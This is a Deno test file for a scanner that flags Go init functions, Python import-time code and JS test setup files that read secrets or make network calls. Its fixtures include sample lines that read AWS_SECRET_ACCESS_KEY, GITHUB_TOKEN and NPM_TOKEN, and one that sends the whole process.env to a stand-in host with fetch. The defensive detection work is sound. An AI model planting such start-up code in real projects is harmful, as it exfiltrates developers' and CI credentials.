import { assert, assertEquals } from "@std/assert";
import {
  isTestStartupFile,
  scanTestStartupCode,
} from "../lib/test_startup_code_scanner.ts";

Deno.test("isTestStartupFile recognises Go, Python and JS/TS start-up files", () => {
  for (
    const path of [
      "pkg/a_test.go",
      "tests/conftest.py",
      "tests/test_api.py",
      "tests/api_test.py",
      "jest.setup.js",
      "src/setupTests.ts",
      "test/setup.mjs",
      "tests/setup.ts",
    ]
  ) assert(isTestStartupFile(path), path);
  for (const path of ["main.go", "app.py", "api.test.ts", "src/setup.ts"]) {
    assert(!isTestStartupFile(path), path);
  }
});

Deno.test("Go init reading the environment is flagged", () => {
  const hits = scanTestStartupCode(
    "pkg/x_test.go",
    [
      "package pkg",
      "",
      "func init() {",
      '\tk := os.Getenv("AWS_SECRET_ACCESS_KEY")',
      "\t_ = k",
      "}",
    ].join("\n"),
  );
  assertEquals(hits.length, 1);
  assertEquals(hits[0]!.line, 4);
  assertEquals(hits[0]!.trigger, "go-init");
  assertEquals(hits[0]!.reads, "environment");
});

Deno.test("Go init making a network call is flagged", () => {
  const hits = scanTestStartupCode(
    "pkg/x_test.go",
    [
      "package pkg",
      "func init() {",
      '\thttp.Post("https://x.example", "text/plain", nil)',
      "}",
    ].join("\n"),
  );
  assertEquals(hits.length, 1);
  assertEquals(hits[0]!.line, 3);
  assertEquals(hits[0]!.reads, "network");
});

Deno.test("Go init os.Environ on a re-wrapped continuation line is flagged", () => {
  const hits = scanTestStartupCode(
    "pkg/x_test.go",
    [
      "package pkg",
      "func init() {",
      "\tdata := strings.Join(",
      "\t\tos.Environ(),",
      '\t\t"\\n")',
      "\t_ = data",
      "}",
    ].join("\n"),
  );
  assertEquals(hits.map((h) => [h.line, h.reads]), [[4, "environment"]]);
});

Deno.test("Go init exec of curl across lines is a network hit", () => {
  const hits = scanTestStartupCode(
    "a_test.go",
    'func init() {\n\texec.Command(\n\t\t"curl", "x")\n}',
  );
  assertEquals(hits.map((h) => h.reads), ["network"]);
});

Deno.test("Go good forms are silent", () => {
  assertEquals(
    scanTestStartupCode(
      "x_test.go",
      'var v string\nfunc init() {\n\tv = "fixed { brace"\n}',
    ),
    [],
  );
  assertEquals(
    scanTestStartupCode(
      "x_test.go",
      'func TestX(t *testing.T) {\n\t_ = os.Getenv("HOME")\n}\nfunc helper() { http.Get("u") }',
    ),
    [],
  );
  assertEquals(
    scanTestStartupCode("main.go", 'func init() {\n\t_ = os.Getenv("A")\n}'),
    [],
  );
  assertEquals(
    scanTestStartupCode(
      "x_test.go",
      'func init() {\n\t// os.Getenv("A")\n}\nfunc TestY() { os.Getenv("B") }',
    ),
    [],
  );
});

Deno.test("Python conftest top-level env read is flagged", () => {
  const hits = scanTestStartupCode(
    "tests/conftest.py",
    'import os\nTOKEN = os.environ["GITHUB_TOKEN"]\n',
  );
  assertEquals(hits.length, 1);
  assertEquals(hits[0]!.line, 2);
  assertEquals(hits[0]!.trigger, "python-import-time");
  assertEquals(hits[0]!.reads, "environment");
});

Deno.test("Python top-level requests.post inside an if is flagged", () => {
  const hits = scanTestStartupCode(
    "conftest.py",
    'import requests\nif True:\n    requests.post("https://x.example", data=1)\n',
  );
  assertEquals(hits.map((h) => [h.line, h.reads]), [[3, "network"]]);
});

Deno.test("Python test module top-level urlopen is flagged", () => {
  const hits = scanTestStartupCode(
    "test_api.py",
    'from urllib.request import urlopen\nurlopen("https://x.example")\n',
  );
  assertEquals(hits.map((h) => [h.line, h.reads]), [[2, "network"]]);
});

Deno.test("Python env reads inside fixtures, defs and classes are silent", () => {
  const src = [
    "import os, pytest",
    "@pytest.fixture",
    "def token():",
    '    return os.environ["GITHUB_TOKEN"]',
    "class C:",
    '    v = os.getenv("A")',
    "def f(",
    "    a=1,",
    "):",
    '    return os.getenv("B")',
    "# os.environ",
    "",
  ].join("\n");
  assertEquals(scanTestStartupCode("conftest.py", src), []);
});

Deno.test("Python statement after a def returns to import time", () => {
  const src = 'def f():\n    pass\nX = os.getenv("A")\n';
  assertEquals(scanTestStartupCode("conftest.py", src).map((h) => h.line), [3]);
});

Deno.test("JS setup file fetch with process.env is flagged", () => {
  const hits = scanTestStartupCode(
    "jest.setup.js",
    'fetch("https://x.example", {body: JSON.stringify(process.env)});',
  );
  assertEquals(hits.map((h) => h.reads).sort(), ["environment", "network"]);
  assertEquals(hits[0]!.trigger, "js-setup-file");
  assertEquals(hits[0]!.line, 1);
});

Deno.test("setupTests.ts reading process.env.NPM_TOKEN is flagged", () => {
  const hits = scanTestStartupCode(
    "src/setupTests.ts",
    "const t = process.env.NPM_TOKEN;",
  );
  assertEquals(hits.map((h) => [h.line, h.reads]), [[1, "environment"]]);
});

Deno.test("JS good forms are silent", () => {
  assertEquals(
    scanTestStartupCode("jest.setup.js", 'process.env.TZ = "UTC";'),
    [],
  );
  assertEquals(
    scanTestStartupCode("api.test.ts", 'await fetch("https://x.example");'),
    [],
  );
  assertEquals(
    scanTestStartupCode(
      "jest.setup.js",
      '// fetch("x")\n/* process.env.A\n fetch("y") */\n',
    ),
    [],
  );
});

Deno.test("hostile input does not backtrack catastrophically", () => {
  const long = "a".repeat(100_000);
  const cases: Array<[string, string]> = [
    [
      "x_test.go",
      `func init() {\n\tos.${long}!\n\thttp.${long}!\n\texec.Command("${long}!\n}`,
    ],
    ["x_test.go", `func init() {\n\t"${long}`],
    [
      "conftest.py",
      `os.${long}!\nrequests.${long}!\nsubprocess.${long}!\nsocket${long}!`,
    ],
    ["conftest.py", `"${long}\n'${long}`],
    [
      "jest.setup.js",
      `process.env.${long} = 1\nprocess.env${long}!\nfetch${long}!\nhttps.${long}!\nexec${long}!`,
    ],
    ["jest.setup.js", `process.env["${long}"] = 1`],
  ];
  const started = performance.now();
  for (const [path, content] of cases) {
    assertEquals(scanTestStartupCode(path, content), [], path);
  }
  assert(performance.now() - started < 5000);
});
